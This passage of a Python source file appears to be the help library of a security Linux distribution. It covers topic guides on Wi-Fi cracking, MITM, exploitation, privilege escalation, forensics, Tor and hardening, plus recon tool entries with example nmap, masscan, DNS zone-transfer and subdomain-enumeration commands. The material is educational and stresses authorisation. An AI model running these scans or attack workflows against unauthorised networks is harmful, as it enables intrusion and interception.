               "bloodhound-python", "ldapdomaindump", "impacket", "certipy", "evil-winrm"],
    ),
    "wireless": dict(
        title="Wi-Fi & wireless security",
        intro=(
            "Wireless testing checks whether nearby networks leak access: weak WPA2 passphrases, "
            "WPS PINs, PMKID-crackable handshakes, or clients that can be de-authenticated. It "
            "needs a wireless adapter that supports monitor mode and packet injection.\n\n"
            "This is the topic with the sharpest legal edge. You may only test networks you own or "
            "have explicit permission to test — capturing or disrupting anyone else's traffic is "
            "wiretapping and a separate offence from 'hacking'. Your own AP, your own lab, only."),
        concepts=[
            ("Monitor mode & injection", "A normal Wi-Fi card only talks to its own network; "
             "monitor mode lets it hear all nearby frames, and injection lets it send raw ones."),
            ("The handshake", "WPA2's 4-way handshake can be captured (often by de-authing a "
             "client to force a reconnect) and then cracked offline against a wordlist."),
            ("PMKID", "Many APs leak a PMKID that yields the same crackable material without "
             "needing a connected client at all."),
            ("WPS", "A convenience PIN feature with a weak design that can hand over the WPA key "
             "on vulnerable routers."),
        ],
        workflow=[
            "Put the adapter in monitor mode and optionally randomise its MAC (macchanger).",
            "Survey the band and pick YOUR target network (airodump-ng, kismet).",
            "Capture a handshake or PMKID (aircrack-ng suite, hcxdumptool; wifite to automate).",
            "Crack the capture offline (aircrack-ng, or feed it to hashcat).",
            "Test WPS only where allowed (reaver).",
        ],
        defense=[
            "Use WPA3, or WPA2 with a long random passphrase that no wordlist holds.",
            "Disable WPS entirely.",
            "Use 802.1X/enterprise auth for anything that matters; segment guest Wi-Fi.",
            "Watch for de-auth floods and rogue APs with a wireless IDS (kismet).",
        ],
        pitfalls=[
            "Testing a network that is not yours 'just to see' — that is the crime, full stop.",
            "A card that does not truly support monitor mode/injection wasting hours.",
            "De-authing broadly and knocking real devices off a shared network.",
        ],
        practice=["Your own router on its own SSID.", "A cheap travel router bought to break.",
                  "The Wi-Fi rooms on TryHackMe (simulated captures, no hardware needed)."],
        tools=["aircrack-ng", "wifite", "reaver", "hcxtools", "hcxdumptool", "bettercap",
               "macchanger", "kismet"],
    ),
    "network": dict(
        title="Network attacks, MITM & sniffing",
        intro=(
            "On a local network an attacker can watch traffic, answer name-resolution requests to "
            "impersonate hosts, and sit between two machines (man-in-the-middle). These techniques "
            "reveal cleartext credentials and let you tamper with traffic. They are powerful and "
            "disruptive — only run them on networks you are authorised to test.\n\n"
            "Understanding them is also the fastest way to understand why encryption, network "
            "segmentation and monitoring exist."),
        concepts=[
            ("Sniffing", "On a switched network you normally see only your own traffic; sniffing "
             "techniques and span/MITM positions widen that view."),
            ("ARP & name-resolution poisoning", "Lying about who owns an IP (ARP) or answering "
             "Windows LLMNR/NBT-NS queries lets you redirect or capture traffic."),
            ("Man-in-the-middle", "Once you sit between two hosts you can read and alter what "
             "passes — the reason plaintext protocols are dangerous."),
            ("Pivoting", "A foothold on one host becomes a route into networks you could not "
             "reach directly (socat, proxychains)."),
        ],
        workflow=[
            "Watch first, passively (wireshark, tcpdump, termshark).",
            "Discover the segment (arp-scan, netdiscover).",
            "Poison name resolution to capture hashes (responder).",
            "Put yourself between hosts (bettercap, ettercap).",
            "Reach internal services through a foothold (socat, proxychains).",
            "Replay or craft packets to probe behaviour (tcpreplay, hping).",
        ],
        defense=[
            "Encrypt everything in transit; a sniffer on cleartext is game over.",
            "Segment the network and use port security / dynamic ARP inspection on switches.",
            "Disable LLMNR/NBT-NS to kill Responder-style capture.",
            "Monitor for ARP anomalies and sudden gateway changes.",
        ],
        pitfalls=[
            "Running a MITM on a production LAN and disrupting real services.",
            "Forgetting that capturing others' traffic is interception, even in testing.",
            "Poisoning broadly instead of targeting the two hosts in scope.",
        ],
        practice=["Two VMs on an isolated lab network.", "Capture your own traffic and read it.",
                  "The 'Network Services' and 'Wireshark' rooms on TryHackMe."],
        tools=["wireshark", "tcpdump", "termshark", "responder", "bettercap", "ettercap",
               "socat", "proxychains", "tcpreplay", "hping", "arp-scan", "netdiscover",
               "mitmproxy", "net-snmp"],
    ),
    "exploitation": dict(
        title="Exploitation & frameworks",
        intro=(
            "Exploitation turns a found weakness into access. Frameworks package exploits, "
            "payloads and sessions so you can work repeatably. On a real engagement, exploitation "
            "is a small, careful step taken only within scope — a crashed production box is a bad "
            "day, and running code you do not understand is how that happens.\n\n"
            "The craft here is restraint and understanding: match the exploit to the confirmed "
            "vulnerability, read it, and know what it will do before you press enter."),
        concepts=[
            ("Match, then understand", "Find the exploit for the exact version you confirmed, then "
             "read it. A borrowed script you do not understand can wipe the target."),
            ("Payloads & shells", "The exploit triggers the bug; the payload is what runs after — "
             "usually a reverse shell that connects back out to you."),
            ("Sessions", "A framework like Metasploit manages the shells you get, so you can "
             "background, route and build on them."),
            ("Windows protocols", "Much enterprise exploitation is protocol abuse (SMB, MSRPC, "
             "Kerberos) via impacket/netexec, not memory corruption."),
        ],
        workflow=[
            "Search for a matching exploit (searchsploit, Metasploit search).",
            "Understand the exploit before running it — read the code.",
            "Use a framework to deliver it and manage sessions (metasploit).",
            "For Windows/AD, use protocol tools (impacket, netexec).",
            "Social-engineering payloads only with explicit written scope (set).",
        ],
        defense=[
            "Patch promptly — most exploited bugs have had fixes for months.",
            "Segment and least-privilege so one exploited box is not the whole network.",
            "Detect reverse shells and known payloads with EDR and egress filtering.",
            "Restrict and monitor the protocols (SMB, WinRM) these tools ride on.",
        ],
        pitfalls=[
            "Running a public exploit blind against production.",
            "Chasing exploitation when the finding was already proven — know when to stop.",
            "Leaving shells, accounts or files behind; clean up everything.",
        ],
        practice=["Metasploitable 2/3 in your lab.", "HackTheBox / TryHackMe boxes.",
                  "Exploit-DB PoCs, read and run in a VM you can revert."],
        tools=["metasploit", "searchsploit", "impacket", "netexec", "set"],
    ),
    "privesc": dict(
        title="Privilege escalation & local enum",
        intro=(
            "A foothold is rarely root. Privilege escalation is going from that limited shell to "
            "full control of the box (root on Linux, SYSTEM/Administrator on Windows). Like recon, "
            "it is overwhelmingly about enumeration: the path up is almost always something already "
            "on the system — a misconfiguration, a weak permission, a stored credential, an "
            "outdated kernel — waiting to be noticed.\n\n"
            "Automated enumeration scripts find the candidates fast; your judgement picks the safe, "
            "reliable one."),
        concepts=[
            ("Enumerate, don't guess", "The win is usually visible in a careful listing of the "
             "system — SUID binaries, sudo rights, cron jobs, writable paths, stored secrets."),
            ("Misconfig over exploit", "Most real privesc is a configuration mistake, not a kernel "
             "0day. Kernel exploits are a last resort — they crash boxes."),
            ("Stored credentials", "Passwords in config files, histories, backups and memory are "
             "everywhere; finding them beats cracking."),
            ("Scheduled tasks & services", "Anything privileged that runs your writable file, or "
             "a path you control, is a ladder up."),
        ],
        workflow=[
            "Run a local enumeration sweep (peass: linpeas; linux-smart-enumeration).",
            "Watch what the system runs over time (pspy) to catch privileged cron/services.",
            "Check the kernel/OS against known escalations (linux-exploit-suggester, searchsploit).",
            "Pick the safest reliable path — prefer misconfig abuse over kernel exploits.",
            "Document exactly what you changed so it can be undone.",
        ],
        defense=[
            "Least privilege: tight sudo, no needless SUID, no secrets in files.",
            "Patch kernels and services; monitor for the enumeration scripts themselves.",
            "Lock down cron/systemd units and the paths they execute.",
            "Run these tools on your own hosts to find the ladders before attackers do.",
        ],
        pitfalls=[
            "Reaching for a kernel exploit first and crashing the box.",
            "Drowning in script output instead of reading it for the one real path.",
            "Not cleaning up the SUID/cron change you made to climb.",
        ],
        practice=["Lin.security and the TryHackMe privesc rooms.",
                  "HackTheBox boxes (the privesc is the point).",
                  "Harden your own VM, then try to escalate on it."],
        tools=["peass", "linux-smart-enumeration", "pspy", "linux-exploit-suggester",
               "searchsploit"],
    ),
    "reversing": dict(
        title="Reverse engineering & binary analysis",
        intro=(
            "Reverse engineering is understanding what a compiled program does without its source: "
            "static analysis reads the disassembly, dynamic analysis runs it under a debugger. It "
            "is core to malware analysis, CTF binary challenges, and finding memory-safety bugs. "
            "Analyse untrusted binaries in a disposable VM with no network.\n\n"
            "It is the slowest, deepest topic here — and the one that most changes how you see "
            "software, because you stop trusting what the source 'should' do and read what the "
            "machine actually does."),
        concepts=[
            ("Static vs dynamic", "Static reads the code without running it (safe, complete but "
             "hard); dynamic runs it under control (concrete but only the paths you hit)."),
            ("Disassembly & decompilation", "A disassembler shows machine instructions; a "
             "decompiler (Ghidra) reconstructs C-like code that is far easier to read."),
            ("Protections", "Modern binaries ship mitigations (NX, stack canaries, ASLR, PIE); "
             "checksec shows which, and they shape any exploit."),
            ("Debugging", "Running under GDB (with pwndbg/gef) lets you watch memory and registers "
             "and understand the program's real behaviour step by step."),
        ],
        workflow=[
            "Triage the file and its protections (file, binwalk, checksec, upx -d if packed).",
            "Read it statically (ghidra for decompilation, radare2 for fast CLI work).",
            "Run it under control (gdb with pwndbg or gef).",
            "Trace its interaction with the system (strace, ltrace).",
            "Find ROP gadgets for exploitation challenges (ropper).",
            "Iterate between static and dynamic views until the logic is clear.",
        ],
        defense=[
            "Compile with all mitigations on (NX, canaries, full RELRO, PIE, fortify).",
            "Do not rely on obfuscation as security — it only buys time.",
            "Strip secrets and keys out of binaries; they are trivial to extract.",
            "Use memory-safe languages where you can.",
        ],
        pitfalls=[
            "Running an unknown/malware binary outside an isolated, network-less VM.",
            "Getting lost in disassembly instead of decompiling first.",
            "Forgetting a binary is packed (upx) and reversing the stub.",
        ],
        practice=["crackmes.one and picoCTF reversing.", "HackTheBox 'rev' and 'pwn' challenges.",
                  "Compile and reverse your own small C programs."],
        tools=["ghidra", "radare2", "gdb", "pwndbg", "gef", "ropper", "checksec", "binwalk",
               "strace", "ltrace", "upx"],
    ),
    "ctf": dict(
        title="CTF, crypto & exploit dev",
        intro=(
            "Capture-the-flag challenges are the fastest way to build hands-on skill, and they lean "
            "on a toolkit of their own: scripting an exploit against a binary or network service, "
            "attacking weak or misused cryptography, and decoding layered puzzles. The skills are "
            "real — exploit-dev and crypto review both show up in professional work — but CTFs "
            "deliberately skip scoping, impact and reporting, so treat them as a gym, not the job.\n\n"
            "Everything here runs against challenge infrastructure provided for you to attack, or "
            "your own code. Nothing else."),
        concepts=[
            ("Scripting the exploit", "pwntools turns 'I understand the bug' into a reliable, "
             "repeatable exploit script against a local or remote binary."),
            ("Crypto is misuse, not maths", "Most crackable crypto in the wild is a weak key, a "
             "reused nonce, or a bad mode — not broken algorithms. Spot the misuse."),
            ("Encoding vs encryption", "Half of 'crypto' challenges are just layered encodings "
             "(base64, hex, XOR). Recognise and peel them before reaching for maths."),
            ("Local then remote", "Develop and debug the exploit locally, then point the same "
             "script at the remote service."),
        ],
        workflow=[
            "Classify the challenge (pwn, crypto, rev, web, forensics).",
            "For pwn: reverse the binary (see the reversing topic), then script it (pwntools).",
            "For crypto: identify the scheme and hunt for the misuse (rsactftool, xortool).",
            "Find gadgets and primitives as needed (ropper, gef).",
            "Automate, then fire at the remote; capture the flag.",
        ],
        defense=[
            "Use vetted crypto libraries with safe defaults; never roll your own.",
            "Generate strong random keys/nonces; never reuse them.",
            "Compile with mitigations (the reversing topic) so bugs are harder to weaponise.",
        ],
        pitfalls=[
            "Reaching for heavy maths when it is just base64 and XOR.",
            "Writing a fragile exploit that works once; make it reliable.",
            "Mistaking CTF speed for the discipline of a real engagement.",
        ],
        practice=["picoCTF (start here), CryptoHack (crypto), pwn.college (exploit dev).",
                  "HackTheBox and CTFtime events.", "Your own deliberately weak code."],
        tools=["python-pwntools", "rsactftool", "xortool", "ropper", "gef", "upx"],
    ),
    "mobile": dict(
        title="Mobile app testing (Android)",
        intro=(
            "Mobile apps hide a lot behind a small screen: hard-coded secrets, weak storage, "
            "insecure API calls and trivial-to-bypass client-side checks. Android testing centres "
            "on pulling an app apart (decompiling the APK), watching and changing what it does at "
            "runtime (dynamic instrumentation), and inspecting its traffic. Test apps you own or "
            "are authorised to assess, on a device or emulator you control.\n\n"
            "iOS uses the same ideas with different tooling; the Android workflow here teaches the "
            "concepts that carry over."),
        concepts=[
            ("The APK is a zip", "An Android app is an archive of compiled Dalvik bytecode and "
             "resources. Decompiling it (jadx) reveals near-source Java and its secrets."),
            ("Static analysis", "Read the decompiled code for hard-coded keys, endpoints, "
             "debug flags and weak crypto before you ever run the app."),
            ("Dynamic instrumentation", "Frida/objection hook a running app to bypass root/SSL "
             "checks, dump memory, and call internal functions live."),
            ("Traffic & ADB", "Most apps are thin clients over an API; proxy their HTTPS and use "
             "adb (android-tools) to pull files, logs and the APK itself."),
        ],
        workflow=[
            "Pull the APK and files from the device (android-tools / adb).",
            "Decompile and read it statically (jadx; dex2jar for the Java toolchain).",
            "Proxy its API traffic (mitmproxy from the web topic; bypass pinning via objection).",
            "Instrument the running app (frida, objection) to defeat client-side checks.",
            "Report: secrets in the binary, weak storage, and anything the API trusts the client for.",
        ],
        defense=[
            "Never trust the client: enforce everything server-side.",
            "Keep no secrets in the APK; use certificate pinning and detect instrumentation.",
            "Encrypt local storage; do not log sensitive data.",
            "Obfuscation slows analysis but is not a control — assume the app is readable.",
        ],
        pitfalls=[
            "Testing an app you do not own or have permission to assess.",
            "Trusting client-side validation you have just seen can be hooked away.",
            "Skipping the static read and missing the secret sitting in plain code.",
        ],
        practice=["DIVA, InsecureBankv2 and the OWASP MASTG crackmes.",
                  "The Android rooms on TryHackMe.", "Your own app, in an emulator you control."],
        tools=["android-tools", "jadx", "dex2jar", "frida", "objection"],
    ),
    "forensics": dict(
        title="Digital forensics & incident response",
        intro=(
            "Forensics recovers and analyses evidence from disks, memory and files — after an "
            "incident, or to answer 'what happened'. The golden rule is to work on copies and never "
            "alter the original. Memory forensics catches what disk forensics misses: running "
            "processes, injected code, network connections and keys.\n\n"
            "This is the defender's deep end: the same curiosity that drives exploitation, pointed "
            "at reconstructing an attacker's steps from what they left behind."),
        concepts=[
            ("Preserve the original", "Image the evidence, hash it, and work only on the copy. "
             "Chain of custody and integrity are everything if it ever matters legally."),
            ("Disk forensics", "Deleted files, slack space and filesystem metadata reveal far more "
             "than the live file listing (sleuthkit, carving tools)."),
            ("Memory forensics", "A RAM capture holds processes, network state, injected code and "
             "secrets that never touch disk (volatility3)."),
            ("Carving & metadata", "Files can be recovered by signature even without a filesystem "
             "(foremost, scalpel), and metadata (exiftool) tells its own story."),
        ],
        workflow=[
            "Preserve the original; image it and hash the image first.",
            "Recover a timeline and deleted files from the disk image (sleuthkit, testdisk).",
            "Carve files by signature where the filesystem is gone (foremost, scalpel).",
            "Analyse a memory capture (volatility3).",
            "Pull strings, URLs and metadata (bulk-extractor, exiftool, binwalk).",
            "Hunt for known-bad patterns across the evidence (yara).",
        ],
        defense=[
            "Centralise and protect logs so there is a timeline to analyse.",
            "Capture volatile data (memory, connections) early in an incident.",
            "Keep clean baselines so you can tell what changed.",
            "Have an IR plan and the imaging kit ready before you need them.",
        ],
        pitfalls=[
            "Working on the original and destroying the evidence.",
            "Ignoring memory and losing the processes/keys that only live there.",
            "No hashing, so nobody can trust what you found.",
        ],
        practice=["The DFIR rooms on TryHackMe and Blue Team Labs Online.",
                  "Volatility sample memory images.", "Image and analyse a VM you infected yourself."],
        tools=["sleuthkit", "volatility3", "foremost", "scalpel", "testdisk", "bulk-extractor",
               "exiftool", "yara", "binwalk"],
    ),
    "stego": dict(
        title="Steganography & data hiding",
        intro=(
            "Steganography hides data inside other files — a message in an image's pixels, a zip "
            "glued onto a PNG, a payload in the least-significant bits. It shows up constantly in "
            "CTFs and occasionally in real malware and data exfiltration. The workflow is to inspect "
            "a file every way you can until the hidden payload reveals itself.\n\n"
            "It rewards stubbornness and a checklist: the data is there; you just have not looked at "
            "it the right way yet."),
        concepts=[
            ("Hiding vs encrypting", "Stego hides the existence of a message; crypto hides its "
             "contents. The two are often layered."),
            ("Appended data", "The simplest trick: extra data after a valid file's end. Metadata "
             "and signatures (exiftool, binwalk) reveal it."),
            ("Bit planes", "Images can carry data in their least-significant bits or colour planes "
             "(zsteg, stegsolve)."),
            ("Passworded stego", "steghide/outguess embed with a passphrase; stegseek brute-forces "
             "it fast."),
        ],
        workflow=[
            "Inspect metadata and look for appended data (exiftool, binwalk).",
            "Carve out anything embedded (foremost, binwalk -e).",
            "For PNG/BMP, test the bit planes (zsteg, stegsolve).",
            "For JPEG with a password, crack/extract (stegseek, outguess).",
            "Think about the challenge's theme — it hints at the method.",
        ],
        defense=[
            "For exfiltration concerns, monitor outbound data volume and odd file types.",
            "Strip metadata and re-encode media on upload to destroy hidden layers.",
        ],
        pitfalls=[
            "Giving up after one tool — stego is a checklist, work all of it.",
            "Missing the obvious appended zip because you never ran binwalk.",
        ],
        practice=["picoCTF and the stego rooms on TryHackMe.",
                  "Hide data yourself, then recover it.", "aperisolve.com for layered image checks."],
        tools=["binwalk", "exiftool", "zsteg", "stegseek", "outguess", "stegsolve", "foremost"],
    ),
    "anonymity": dict(
        title="Anonymity & Tor",
        intro=(
            "Anonymity means the sites and services you use cannot tell who or where you are, "
            "and the network you sit on cannot tell what you do. Tor gets you most of the way by "
            "relaying traffic through three volunteer servers, so no single one knows both who "
            "you are and what you reach. monodot's anonymous mode (monodot-anon) sends every "
            "TCP connection and DNS lookup on the computer through Tor, blocks everything else, "
            "and reconnects with a random MAC address.\n\n"
            "Tools are the easy half. People are deanonymised by what they do: logging in to "
            "their own accounts, reusing a username, a browser fingerprint, a document's "
            "metadata, or one connection made before the protection was on."),
        concepts=[
            ("Transparent proxy vs Tor Browser", "Anonymous mode pushes all traffic through "
             "Tor, but your normal browser still has its cookies, logins and a unique "
             "fingerprint. Tor Browser is built so every user looks the same; use it for the web."),
            ("Kill switch", "If Tor stops, a good setup cuts the network instead of falling back "
             "to a direct connection. monodot-anon refuses every packet that is not Tor's own."),
            ("What Tor cannot carry", "Only TCP. UDP (games, voice, QUIC), ICMP (ping) and IPv6 "
             "are blocked in anonymous mode, and so is your local network."),
            ("Exit nodes", "The last relay sees your traffic as it leaves Tor. Anything not "
             "encrypted end to end (plain HTTP, old mail protocols) can be read or changed there."),
            ("Local identifiers", "The MAC address and the DHCP hostname identify the computer "
             "to the network you join; anonymous mode randomises the first and hides the second."),
        ],
        workflow=[
            "Decide what you are hiding and from whom: a website, your network, your ISP.",
            "Turn anonymous mode on (menu: Anonymous mode, or sudo monodot-anon start).",
            "Wait for Tor to connect, then confirm: monodot-anon status --check.",
            "Browse with Tor Browser (torbrowser-launcher); keep other apps closed.",
            "Never sign in to an account tied to your real identity in the same session.",
            "Turn it off when done (sudo monodot-anon stop); a reboot also ends it.",
        ],
        defense=[
            "Defenders see Tor as connections to known relay addresses; the relay list is public.",
            "Sites can block or challenge Tor exits, and many do for sign-ups and payments.",
            "Rate limits and behaviour, not IP addresses, are what stop abuse from Tor.",
        ],
        pitfalls=[
            "Thinking a VPN-like switch makes you anonymous while you stay logged in everywhere.",
            "Opening downloaded documents while online: they can fetch resources outside Tor.",
            "Expecting games, voice chat or LAN devices to work in anonymous mode; they cannot.",
            "Using anonymity to test systems you are not authorised to test. It is still illegal.",
        ],
        practice=["Turn anonymous mode on and compare monodot-anon status --check with it off.",
                  "Watch Tor's circuits with nyx while you browse.",
                  "Read the Tor Project's support pages: support.torproject.org"],
        tools=["monodot-anon", "torbrowser-launcher", "tor", "nyx", "torsocks", "macchanger"],
    ),
    "defense": dict(
        title="Hardening & blue team",
        intro=(
            "Offence informs defence. The same knowledge lets you harden a system, watch it, and "
            "catch an intruder: audit configuration against benchmarks, scan for malware and "
            "rootkits, write detection rules, filter the network, and read the logs an attacker "
            "generates. Every monodot install can be audited and hardened with these.\n\n"
            "This is where the whole library pays off. You learned to attack so you could defend; "
            "this topic is the defending."),
        concepts=[
            ("Harden the surface", "Shrink what can be attacked: patch, disable services, enforce "
             "least privilege, and measure against a benchmark (lynis)."),
            ("Integrity & rootkits", "Know what 'good' looks like so you can detect tampering "
             "(aide file integrity, rkhunter/chkrootkit)."),
            ("Detect & respond", "Network and host intrusion detection (suricata), log/event "
             "hunting (chainsaw), and live querying of fleet state (osquery)."),
            ("Contain the blast radius", "Firewalls (nftables/firewalld/ufw) and segmentation mean "
             "one compromise is not the whole estate."),
        ],
        workflow=[
            "Audit the system against hardening benchmarks and fix the findings (lynis).",
            "Baseline file integrity and watch for change (aide).",
            "Check for rootkits and malware (rkhunter, chkrootkit, clamav).",
            "Filter the network and default-deny (ufw/firewalld/nftables).",
            "Detect: run IDS and hunt logs (suricata, chainsaw, osquery), write rules (yara).",
            "Verify your own exposure from the outside (nmap against yourself).",
        ],
        defense=[
            "Defence in depth: no single control is enough.",
            "Patch fast and reduce attack surface — most incidents start with the basics.",
            "Log centrally, alert meaningfully, and practise the response.",
            "Test your defences by attacking yourself with the rest of this library.",
        ],
        pitfalls=[
            "Buying detection tools but never reading their output.",
            "Hardening once and never re-checking as the system drifts.",
            "Alert fatigue — tuning matters as much as coverage.",
        ],
        practice=["Harden a VM, then attack it with the other topics.",
                  "Blue Team Labs Online and the TryHackMe SOC path.",
                  "Run lynis and osquery on your own monodot install."],
        tools=["lynis", "aide", "rkhunter", "chkrootkit", "clamav", "suricata", "fail2ban",
               "firewalld", "ufw", "chainsaw", "osquery", "yara", "nmap"],
    ),
}
TOOLS = {}

# ============================ RECON ============================
TOOLS["nmap"] = dict(pkg="nmap", title="Nmap — network & port scanner", oneliner="The standard tool for discovering hosts, ports, services and versions.", body="""\
Nmap finds live hosts and open ports, identifies services and versions, and runs
scripts (NSE) for deeper checks. It is the first active-recon tool you reach for.

  nmap -sn 10.0.0.0/24                 # ping sweep: which hosts are up (no port scan)
  nmap -p- 10.0.0.5                    # scan all 65535 TCP ports
  nmap -sV -sC -p 22,80,443 10.0.0.5   # versions + default scripts on named ports
  nmap -sV -O 10.0.0.5                 # service versions + OS guess (needs root)
  nmap -sU --top-ports 50 10.0.0.5     # top 50 UDP ports (slow)
  nmap -A -T4 10.0.0.5                 # aggressive: versions, OS, scripts, traceroute
  nmap --script vuln 10.0.0.5          # run the 'vuln' category of NSE scripts
  nmap -oA scan 10.0.0.5               # save output in all formats (scan.nmap/.gnmap/.xml)

Flags: -sS SYN scan (default as root), -sT connect scan, -Pn skip host discovery,
-T0..T5 timing (T4 fast, T1 stealthy), --open show only open ports.
Practice target: nmap -sV scanme.nmap.org  (public, you are allowed to scan it).
Docs: man nmap · https://nmap.org/book/""")

TOOLS["rustscan"] = dict(pkg="rustscan", title="RustScan — fast port pre-scanner", oneliner="Scans all ports in seconds, then hands the open ones to Nmap.", body="""\
RustScan sweeps every port very fast, then pipes the open ones into Nmap for the
slow, detailed work. Use it to turn a full-port scan from minutes into seconds.

  rustscan -a 10.0.0.5                       # scan all ports, auto-run nmap -A on open ones
  rustscan -a 10.0.0.5 -r 1-1000             # only ports 1-1000
  rustscan -a 10.0.0.5 -- -sV -sC            # pass flags after -- straight to nmap
  rustscan -a 10.0.0.0/24 -g                 # 'greppable' one-line-per-host output
  rustscan -a 10.0.0.5 -b 2000               # batch size (lower it on flaky networks)

-b controls how many ports are probed at once; too high on a bad link gives false
negatives. Everything after -- is standard Nmap, so all your Nmap flags still work.
Docs: rustscan --help · https://rustscan.github.io/RustScan/""")

TOOLS["masscan"] = dict(pkg="masscan", title="Masscan — internet-scale port scanner", oneliner="Scans huge IP ranges extremely fast; use low rates on networks you share.", body="""\
Masscan is the fastest port scanner, built for scanning large ranges. It only finds
open ports (no service detection) — follow up with Nmap. Its speed can overwhelm
networks and trip IDS, so keep --rate sane unless you own the whole path.

  masscan 10.0.0.0/16 -p80,443 --rate 1000       # scan a /16 for two ports at 1000 pkt/s
  masscan 10.0.0.5 -p0-65535 --rate 500          # all ports on one host
  masscan 10.0.0.0/24 --top-ports 100            # the 100 most common ports
  masscan -p80 10.0.0.0/24 -oL out.txt           # list output for later parsing
  masscan --rate 100 ...                          # be polite / stealthy on shared links

Needs root (raw sockets). --rate is packets/second across the WHOLE scan — start low.
Masscan has its own TCP stack; exclude your own addresses with --excludefile.
Docs: man masscan · https://github.com/robertdavidgraham/masscan""")

TOOLS["amass"] = dict(pkg="amass", title="Amass — subdomain enumeration & mapping", oneliner="Maps an organisation's external attack surface from DNS and OSINT.", body="""\
Amass discovers subdomains and maps the external footprint of a domain using many
passive OSINT sources, plus optional active resolution. Great for widening scope
inside an authorised engagement.

  amass enum -passive -d example.com             # passive only: no traffic to the target
  amass enum -active -d example.com -o subs.txt  # active resolution, save results
  amass enum -brute -d example.com               # brute-force subdomains with a wordlist
  amass intel -d example.com -whois              # find related domains via WHOIS
  amass db -d example.com -show                  # show results stored from earlier runs

Passive mode is safe recon (queries third parties, not the target). Active mode
resolves names against the target's DNS. Add API keys in the config for more sources.
Docs: amass enum -h · https://github.com/owasp-amass/amass""")

TOOLS["subfinder"] = dict(pkg="subfinder", title="subfinder — passive subdomain finder", oneliner="Fast, passive subdomain discovery from public sources.", body="""\
subfinder finds subdomains purely from passive sources (certificate logs, DNS
aggregators), so it sends nothing to the target. It is the quick first step before
resolving and scanning what it finds.

  subfinder -d example.com                       # list discovered subdomains
  subfinder -d example.com -o subs.txt           # save to a file
  subfinder -dL domains.txt -o all.txt           # many root domains from a file
  subfinder -d example.com -all                  # use every source (slower, more results)
  subfinder -d example.com -silent | httpx       # pipe into a live-host checker

Pair it with a resolver/prober to find which subdomains are actually live, then scan
only those. Add API keys in ~/.config/subfinder for more coverage.
Docs: subfinder -h · https://github.com/projectdiscovery/subfinder""")

TOOLS["dnsrecon"] = dict(pkg="dnsrecon", title="dnsrecon — DNS enumeration", oneliner="Pulls records, attempts zone transfers and brute-forces names.", body="""\
dnsrecon enumerates DNS: standard records, zone transfers (a classic misconfig that
dumps every record), and subdomain brute force. DNS often reveals internal hostnames
and infrastructure.

  dnsrecon -d example.com                        # standard records (A, MX, NS, SOA, TXT)
  dnsrecon -d example.com -t axfr                # try a zone transfer on each nameserver
  dnsrecon -d example.com -D wordlist.txt -t brt # brute-force subdomains from a wordlist
  dnsrecon -r 10.0.0.0/24                         # reverse-lookup a range (PTR records)
  dnsrecon -d example.com -t std -j out.json      # JSON output

A successful AXFR (zone transfer) is itself a finding — report it. Use a subdomain
wordlist from seclists for -t brt.
Docs: dnsrecon -h · https://github.com/darkoperator/dnsrecon""")

TOOLS["dnsenum"] = dict(pkg="dnsenum", title="dnsenum — DNS info gathering", oneliner="All-in-one DNS record dump, zone-transfer test and subdomain brute force.", body="""\
dnsenum gathers DNS information in one run: records, nameservers, MX, zone-transfer
attempts, Google scraping and subdomain brute force. Overlaps dnsrecon; either is fine.

  dnsenum example.com                            # full default enumeration
  dnsenum --enum example.com                     # shortcut for common thorough options
  dnsenum -f wordlist.txt example.com            # brute-force subdomains from a file
  dnsenum --dnsserver 8.8.8.8 example.com        # use a specific resolver
  dnsenum -o out.xml example.com                 # save XML output

The zone-transfer attempt runs automatically — watch for a server that allows it.
Docs: dnsenum -h · https://github.com/fwaeytens/dnsenum""")

TOOLS["whois"] = dict(pkg="whois", title="whois — domain & IP registration lookup", oneliner="Who owns a domain or IP block, and their contact/registrar data.", body="""\
whois queries registration databases for a domain or IP: owner, registrar, name
servers, dates, and the netblock an IP belongs to. Pure passive recon.

  whois example.com                              # domain registration details
  whois 8.8.8.8                                  # which org owns this IP / netblock
  whois -h whois.arin.net 8.8.8.8                # query a specific WHOIS server
  whois AS15169                                  # look up an autonomous system number

Use it to confirm an IP is actually in your target's range before scanning, and to
find the netblocks and related domains in scope.
Docs: man whois""")

TOOLS["dig"] = dict(pkg="bind", title="dig — DNS lookup", oneliner="The precise way to query any DNS record type.", body="""\
dig is the surgical DNS query tool: ask any record type, any server, and read the
raw answer. Essential for verifying what subfinder/amass report.

  dig example.com A                              # IPv4 address record
  dig example.com MX +short                      # mail servers, terse output
  dig example.com ANY                            # all record types (often filtered now)
  dig @8.8.8.8 example.com                        # ask a specific resolver
  dig axfr @ns1.example.com example.com          # attempt a zone transfer
  dig -x 8.8.8.8                                  # reverse lookup (PTR) for an IP

+short trims to just the answer. A working axfr dumps the whole zone — a finding.
The `bind` package also gives you `host` and `nslookup`.
Docs: man dig""")

TOOLS["whatweb"] = dict(pkg="monodot-whatweb", title="WhatWeb — web technology fingerprinter", oneliner="Identifies a website's server, CMS, frameworks and plugins.", body="""\
WhatWeb fingerprints what a website runs — server, CMS, JS libraries, analytics,
versions — from a single request. Knowing the stack tells you which later tools to use
(e.g. WordPress -> wpscan).

  whatweb example.com                            # one-line summary of the tech stack
  whatweb -v example.com                         # verbose: every plugin that matched
  whatweb -a 3 example.com                       # aggression 3 = more probes, more detail
  whatweb -i urls.txt                            # scan many URLs from a file
  whatweb --log-json out.json example.com        # machine-readable output

Aggression 1 is a single stealthy request; 3-4 send more probes. Run it early so the
result steers the rest of your web testing.
Docs: whatweb -h · https://github.com/urbanadventurer/WhatWeb""")

TOOLS["wafw00f"] = dict(pkg="wafw00f", title="wafw00f — web firewall detector", oneliner="Detects whether a web app firewall sits in front of a site.", body="""\
wafw00f tells you if a WAF (Cloudflare, AWS WAF, ModSecurity, ...) is protecting a
site, and often which one. Knowing the WAF explains blocked requests and shapes how
you tune later scans.

  wafw00f example.com                            # detect and name the WAF, if any
  wafw00f -a example.com                         # test against ALL known WAF signatures
  wafw00f -i urls.txt                            # check many sites from a file
  wafw00f -l                                     # list every WAF it can recognise

If a WAF is present, slow your scanners down and expect filtering; a 403 on benign
paths usually means the WAF, not the app.
Docs: wafw00f -h · https://github.com/EnableSecurity/wafw00f""")

TOOLS["enum4linux-ng"] = dict(pkg="enum4linux-ng", title="enum4linux-ng — SMB/Windows enumeration", oneliner="Pulls users, shares, groups and policy from Windows/Samba over SMB.", body="""\
enum4linux-ng enumerates Windows and Samba hosts over SMB: shares, users, groups,
password policy and OS info — often without credentials. A rewrite of the classic
enum4linux. Point it at port 445.

  enum4linux-ng 10.0.0.5                         # full default enumeration
